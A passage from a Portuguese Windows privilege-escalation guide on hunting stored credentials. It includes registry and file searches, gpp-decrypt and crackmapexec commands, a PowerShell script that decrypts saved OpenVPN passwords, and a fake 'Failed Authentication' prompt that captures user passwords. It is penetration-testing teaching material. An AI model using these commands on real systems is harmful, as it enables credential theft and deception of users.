O arquivo separado `Openfire\conf\openfire.xml` pode revelar as portas configuradas e a interface de vinculação do console de administração, mesmo quando é usado um banco de dados externo. O Openfire costuma vincular seu console de administração à interface de loopback; ainda assim, uma conta local pode acessar o endereço se o serviço de escuta estiver em execução. Verifique em conjunto o serviço de escuta efetivo, a função de administrador autorizada, a política de envio de plugins e a identidade do serviço Openfire. Um administrador que possa instalar um plugin pode fazer com que o código do plugin seja executado no contexto do serviço, que pode ter privilégios elevados quando o serviço é executado como LocalSystem. Uma senha de conta correspondente ou um caminho de configuração legível, por si só, não comprova acesso ao console de administração nem execução de código. Consulte o [guia de instalação e gerenciamento de plugins do fornecedor](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) e a [propriedade da API para envio de plugins](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Configuração do servidor de gerenciamento forense

As configurações do servidor Velociraptor, comumente chamadas de `server.config.yaml`, podem conter a `CA.private_key` da CA interna. Se um usuário com menos privilégios puder ler essa chave, talvez consiga emitir um certificado de cliente da API. Se isso levar a privilégios mais elevados depende das funções de usuário do servidor, da acessibilidade da API e da identidade sob a qual o servidor ou o agente de destino é executado. Uma configuração de cliente contém materiais diferentes; encontrar uma não comprova acesso à CA do servidor. Algumas implantações mantêm a chave privada da CA offline; portanto, uma configuração do servidor legível também pode não conter a chave de assinatura.

Em um servidor Windows, inspecione a ACL da configuração do **servidor** no diretório de instalação e de quaisquer cópias de backup protegidas. Um local possível é `%ProgramFiles%\VelociraptorServer\server.config.yaml`; use o caminho configurado para o serviço se for diferente. Confirme que a identidade atual pode ler o arquivo e que `CA.private_key` está realmente presente. Evite imprimir a chave privada nos registros ou na saída da enumeração. O fluxo `config api_client` do fornecedor usa a chave da CA para emitir um certificado de cliente, mas também é necessária uma função efetiva no servidor; criar ou alterar uma pode exigir acesso de gravação ao armazenamento de dados ou uma reinicialização. Uma identidade privilegiada existente no servidor pode oferecer um caminho, mesmo quando essas gravações não estão disponíveis. As consultas à API com direitos de execução são executadas no contexto do servidor ou agente relevante, que pode ter privilégios elevados.

Proteja a configuração do servidor e os backups com ACLs restritivas, mantenha a chave de assinatura da CA offline sempre que possível e limite as funções da API e o acesso aos listeners. Consulte a [documentação da API do Velociraptor](https://docs.velociraptor.app/docs/server_automation/server_api/) e as [orientações sobre configuração de segurança](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>Credenciais do Putty

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

O Solar-PuTTY é um gerenciador de sessões separado. Seu armazenamento nativo criptografado pode estar em `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, enquanto um backup de sessão exportado pode ter o nome `sessions-backup.dat` e ser armazenado em outro local. O [guia de exportação da SolarWinds](https://thwack.solarwinds.com/discussion/comment/115591) informa que as exportações são criptografadas com senha e podem conter sessões, chaves, scripts, etiquetas e relações; o [fórum de suporte](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) identifica o armazenamento nativo. Verifique primeiro as permissões e os caminhos dos arquivos. Encontrar qualquer um dos arquivos não revela sua senha nem comprova que alguma credencial salva ainda seja válida ou tenha privilégios mais elevados.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Chaves de host SSH do Putty

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>Chaves SSH no registro

Chaves privadas SSH podem ser armazenadas na chave do registro `HKCU\Software\OpenSSH\Agent\Keys`, então verifique se há algo interessante nela:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Se encontrar alguma entrada nesse caminho, provavelmente será uma chave SSH salva. Ela é armazenada criptografada, mas pode ser facilmente descriptografada usando [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Mais informações sobre essa técnica aqui: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Se o serviço `ssh-agent` não estiver em execução e você quiser que ele inicie automaticamente na inicialização, execute:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Parece que essa técnica não é mais válida. Tentei criar algumas chaves SSH, adicioná-las com `ssh-add` e fazer login via SSH em uma máquina. O registro HKCU\Software\OpenSSH\Agent\Keys não existe e o Procmon não identificou o uso de `dpapi.dll` durante a autenticação com chave assimétrica.

### <span class="translation-source-anchor" id="unattended-files"></span>Arquivos de instalação autônoma

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Você também pode procurar esses arquivos usando **metasploit**: _post/windows/gather/enum_unattend_

Exemplo de conteúdo:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Backups de SAM e SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Arquivos de backup legíveis do Windows Imaging (`.wim`) também podem conter os hives offline `SAM`, `SECURITY` e `SYSTEM`. Priorize diretórios de backup ou imagem acessíveis localmente e inspecione os **nomes dos membros** de uma imagem antes de extrair qualquer conteúdo; o nome de arquivo `.wim`, por si só, não comprova a exposição dos hives, e as imagens comuns `install.wim`, `boot.wim` e de recuperação frequentemente são pistas falsas. Um compartilhamento SMB é um caminho de acesso separado e só deve ser verificado quando estiver no escopo. Consulte as [orientações da Microsoft sobre imagens do Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) e a [referência de arquivos de hive do Registro](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="cloud-credentials"></span>Credenciais na nuvem

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Lista de sites da McAfee.xml

Procure um arquivo chamado **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Senha do GPP em cache

Anteriormente, havia um recurso que permitia implantar contas de administrador local personalizadas em um grupo de máquinas por meio das Preferências de Política de Grupo (GPP). No entanto, esse método apresentava falhas de segurança significativas. Primeiro, os Objetos de Política de Grupo (GPOs), armazenados como arquivos XML no SYSVOL, podiam ser acessados por qualquer usuário do domínio. Segundo, as senhas nesses GPPs, criptografadas com AES256 usando uma chave padrão documentada publicamente, podiam ser descriptografadas por qualquer usuário autenticado. Isso representava um risco sério, pois poderia permitir que usuários obtivessem privilégios elevados.

Para mitigar esse risco, foi desenvolvida uma função para procurar arquivos GPP armazenados localmente em cache que contenham um campo "cpassword" não vazio. Ao encontrar um arquivo desse tipo, a função descriptografa a senha e retorna um objeto personalizado do PowerShell. Esse objeto inclui detalhes sobre o GPP e a localização do arquivo, ajudando a identificar e corrigir essa vulnerabilidade de segurança.

Procure estes arquivos em `C:\ProgramData\Microsoft\Group Policy\history` ou em _**C:\Documents e Settings\All Users\Application Data\Microsoft\Group Policy\history** (anterior ao Windows Vista)_ :

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Para descriptografar o cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Usando o crackmapexec para obter as senhas:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Configuração web do IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Exemplo de web.config com credenciais:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Arquivos de backup no diretório raiz da Web do IIS

Um backup ZIP antigo colocado diretamente em um diretório raiz da Web servido pode expor arquivos de configuração anteriores e credenciais reutilizáveis. Verifique o caminho físico configurado para o site e se o arquivo realmente pode ser acessado por HTTP antes de considerá-lo uma exposição. O caminho padrão `C:\inetpub\wwwroot` é apenas um candidato. Um inventário local rápido pode listar nomes e tamanhos sem abrir os arquivos:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

O nome de um arquivo compactado não comprova que ele contenha um segredo nem que uma credencial recuperada conceda privilégios mais altos.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Credenciais do OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Registos

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Solicitar credenciais

Você sempre pode **pedir ao usuário que insira as próprias credenciais ou as de outro usuário** se achar que ele pode conhecê-las (observe que **pedir** diretamente ao cliente as **credenciais** é realmente **arriscado**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Possíveis nomes de arquivos que contêm credenciais**

Arquivos conhecidos que, há algum tempo, continham **senhas** em **texto simples** ou **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Variante da lista de nomes de arquivos sem a extensão do Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Os bancos de dados do Password Safe v3 geralmente usam a extensão `.psafe3`. Trate um nome de arquivo correspondente como um possível cofre criptografado; sua presença não comprova que você pode lê-lo, desbloqueá-lo ou usar quaisquer credenciais armazenadas. Ao verificar onde esses arquivos estão armazenados, examine os perfis de usuário acessíveis e as raízes configuradas para compartilhamento de arquivos.

Um arquivo KeePass `.kdbx` legível também é apenas uma pista de que há um cofre criptografado. Para desbloqueá-lo, é necessária a senha-mestra verdadeira e quaisquer fatores configurados, como arquivo de chave ou conta. Se uma análise autorizada encontrar um par de hashes LM:NT em uma entrada, confirme a conta indicada e se o hash NT está atualizado e é aceito pelo serviço NTLM do destino antes de considerar o [pass-the-hash](../ntlm/README.md#pass-the-hash). Uma entrada do cofre não concede, por si só, privilégios de Administrador ou SYSTEM; o acesso remoto ao serviço, os direitos da conta e qualquer etapa separada de execução do serviço também precisam estar disponíveis. O inventário deve informar o caminho do cofre e se ele pode ser lido, sem exibir o banco de dados nem as credenciais armazenadas.

Pesquise todos os arquivos sugeridos:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Variante do comando de pesquisa sem a extensão do Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Credenciais na Lixeira

Você também deve verificar a Lixeira em busca de credenciais

Verifique as entradas acessíveis da Lixeira em busca de backups excluídos e arquivos de configuração, além de arquivos cujos nomes mencionem explicitamente credenciais. Um backup útil `.7z`, `.zip` ou `.rar` pode ter meses e usar um nome de arquivo comum. O Windows armazena o caminho original e a hora da exclusão em um registro `$I`, e o arquivo excluído como a entrada `$R` correspondente; inspecione os metadados e confirme se a identidade atual tem acesso de leitura antes de abrir um arquivo compactado. A visibilidade depende do volume, do SID do usuário e das permissões do arquivo; portanto, uma listagem vazia não prova que não exista um backup recuperável. Trate o nome de um arquivo compactado como um candidato a análise, não como prova de que ele contém um segredo válido.

Um arquivo `.pfx` excluído e acessível também pode ser uma pista de **assinatura de código** . Se contiver uma chave privada acessível, ela poderá assinar um script do PowerShell alterado; [o PowerShell exige um certificado de assinatura de código com uma chave privada](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), e [as regras de editor do AppLocker avaliam a identidade do signatário e o escopo da regra](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). A execução entre contas exige que a identidade atual possa modificar o script exato, que uma regra efetiva aceite a assinatura resultante para o script e a conta de destino e que uma tarefa agendada ou outro consumidor com privilégios mais altos realmente o execute. Um nome de arquivo `.pfx`, o titular de um certificado ou um script gravável, por si só, não comprovam essa cadeia. Revise os metadados, as ACLs, a política e o comando agendado antes de abrir material de chave privada ou acionar a tarefa.

Examine também bancos de dados acessíveis de perfis de clientes de mensagens, notas e arquivos recebidos em busca de indícios de credenciais. Uma exportação de recuperação do BitLocker pode estar armazenada como HTML ou TXT, às vezes dentro de um arquivo de backup com nome definido. Esse material pode permitir acesso a um volume de dados criptografado separado que contém backups antigos; inspecione o volume e o arquivo somente quando o acesso for autorizado. Se um backup incluir `NTDS.dit`, a recuperação offline de credenciais de domínio também exigirá o hive `SYSTEM` correspondente, conforme descrito no [fluxo de trabalho de backup e grupos privilegiados](../active-directory-methodology/privileged-groups-and-token-privileges.md). Nomes de arquivos e um volume bloqueado, por si sós, não comprovam a existência de uma chave de recuperação utilizável ou de um backup de domínio.

Para **recuperar senhas** salvas por vários programas, você pode usar: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>No registro

**Outras possíveis chaves de registro com credenciais**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Extrair chaves do OpenSSH do registro.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Histórico dos navegadores

Você deve procurar bancos de dados nos quais são armazenadas senhas do **Chrome ou Firefox** .\
Você deve procurar bancos de dados nos quais são armazenadas senhas do **Chrome, Edge ou Firefox** .\
Verifique também o histórico, os favoritos e os favoritos do navegador; talvez algumas **senhas estejam** armazenadas ali.

No perfil convencional **Default** do Edge do usuário atual, `Login Data` fica em `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, enquanto `Local State` fica no diretório pai `User Data`. [A Microsoft documenta a localização padrão do perfil](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); outro perfil ou uma política `UserDataDir` pode alterá-la. A presença do arquivo é apenas um indício de armazenamento de credenciais: confirme se os arquivos podem ser lidos, se o contexto DPAPI do usuário aplicável ou outro material de chave autorizado está disponível e se um login salvo pertence a uma conta com mais privilégios. A enumeração apenas de caminhos não precisa abrir o banco de dados nem exibir senhas descriptografadas.

Para o Firefox, a [Mozilla documenta](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) que `key4.db` e `logins.json` do perfil são, respectivamente, o arquivo de chave e o arquivo de logins criptografados. A presença deles é apenas um indício: verifique se ambos os arquivos podem ser lidos, se há entradas salvas e se uma senha principal protege a chave antes de concluir que as credenciais podem ser usadas. Se uma credencial recuperada pertencer a uma conta de domínio, examine separadamente os direitos efetivos de controle de grupo dessa conta e os [direitos de leitura ou descriptografia de senhas do LAPS](../active-directory-methodology/laps.md) do grupo; artefatos do navegador, por si sós, não comprovam uma via de acesso de administrador.

Ferramentas para extrair senhas dos navegadores:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Sobrescrita de DLL COM**

**Component Object Model (COM)** é uma tecnologia integrada ao sistema operacional Windows que permite a **intercomunicação** entre componentes de software escritos em linguagens diferentes. Cada componente COM é **identificado por meio de um ID de classe (CLSID)** e cada componente expõe funcionalidades por meio de uma ou mais interfaces, identificadas por IDs de interface (IIDs).

As classes e interfaces COM são definidas no registro, respectivamente, em **HKEY\CLASSES\ROOT\CLSID** e **HKEY\CLASSES\ROOT\Interface** . Este registro é criado pela mesclagem de **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Dentro dos CLSIDs deste registro, você pode encontrar a subchave **InProcServer32** , que contém um **valor padrão** apontando para uma **DLL** e um valor chamado **ThreadingModel** , que pode ser **Apartment** (thread única), **Free** (múltiplas threads), **Both** (uma ou várias threads) ou **Neutral** (independente de thread).

![Histórico dos navegadores - Sobrescrita de DLL COM: Dentro dos CLSIDs deste registro, você pode encontrar a subchave InProcServer32, que contém um valor padrão apontando para uma DLL e um valor...](<../../images/image (729).png>)

Basicamente, se você conseguir **sobrescrever qualquer uma das DLLs** que serão executadas, poderá **escalar privilégios** se essa DLL for executada por outro usuário.

Para saber como os invasores usam o sequestro de COM como mecanismo de persistência, consulte:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Busca genérica por senhas em arquivos e no registro**

**Buscar conteúdo em arquivos**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Buscar um arquivo por um nome específico**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Buscar nomes de chaves e senhas no registro**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Ferramentas de busca por senhas

[**MSF-Credentials Plugin**](https://github.com/carlospolop/MSF-Credentials) **é um plugin do msf** que criei para **executar automaticamente todos os módulos POST do Metasploit que procuram credenciais** no sistema da vítima.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) procura automaticamente todos os arquivos mencionados nesta página que contêm senhas.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) é outra excelente ferramenta para extrair senhas de um sistema.

A ferramenta [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) procura **sessões**, **nomes de usuário** e **senhas** de várias ferramentas que armazenam esses dados em texto simples (PuTTY, WinSCP, FileZilla, SuperPuTTY e RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Manipuladores vazados

Imagine que **um processo em execução como SYSTEM abra um novo processo** (`OpenProcess()`) com **acesso total**. O mesmo processo **também cria um novo processo** (`CreateProcess()`) **com poucos privilégios, mas herdando todos os identificadores abertos do processo principal**.\
Então, se você tiver **acesso total ao processo com poucos privilégios**, poderá obter o **identificador aberto para o processo privilegiado criado** com `OpenProcess()` e **injetar um shellcode**.\
[Leia este exemplo para saber mais sobre **como detectar e explorar essa vulnerabilidade**.](leaked-handle-exploitation.md)\
[Leia este **outro artigo para uma explicação mais completa sobre como testar e abusar de outros identificadores abertos de processos e threads herdados com diferentes níveis de permissões (não apenas acesso total)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Falsificação de identidade de cliente de Named Pipe

Segmentos de memória compartilhada, chamados de **pipes**, permitem a comunicação entre processos e a transferência de dados.

O Windows oferece um recurso chamado **Named Pipes**, que permite que processos não relacionados compartilhem dados, até mesmo em redes diferentes. Isso se assemelha a uma arquitetura cliente/servidor, com funções definidas como **servidor de named pipe** e **cliente de named pipe**.

Quando os dados são enviados por um **cliente** através de um pipe, o **servidor** que configurou o pipe pode **assumir a identidade** do **cliente**, desde que tenha os direitos **SeImpersonate** necessários. Identificar um **processo privilegiado** que se comunica por um pipe que você pode imitar cria uma oportunidade de **obter privilégios mais elevados** ao adotar a identidade desse processo quando ele interagir com o pipe que você configurou. Para obter instruções sobre como executar esse ataque, há guias úteis [**aqui**](named-pipe-client-impersonation.md) e [**aqui**](#from-high-integrity-to-system).

Além disso, a ferramenta a seguir permite **interceptar a comunicação de um named pipe com uma ferramenta como o Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **e esta ferramenta permite listar e ver todos os pipes para encontrar escalonamentos de privilégios** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Gravação remota de DWORD no tapsrv de telefonia para execução remota de código

O serviço de Telefonia (TapiSrv), no modo servidor, expõe `\\pipe\\tapsrv` (MS-TRP). Um cliente remoto autenticado pode abusar do caminho de eventos assíncronos baseado em mailslot para transformar `ClientAttach` em uma **gravação de 4 bytes** arbitrária em qualquer arquivo existente gravável por `NETWORK SERVICE`; em seguida, pode obter direitos de administrador de Telefonia e carregar uma DLL arbitrária como o serviço. Fluxo completo:

- `ClientAttach` com `pszDomainUser` definido como um caminho existente gravável → o serviço o abre por meio de `CreateFileW(..., OPEN_EXISTING)` e o usa para gravações de eventos assíncronos.
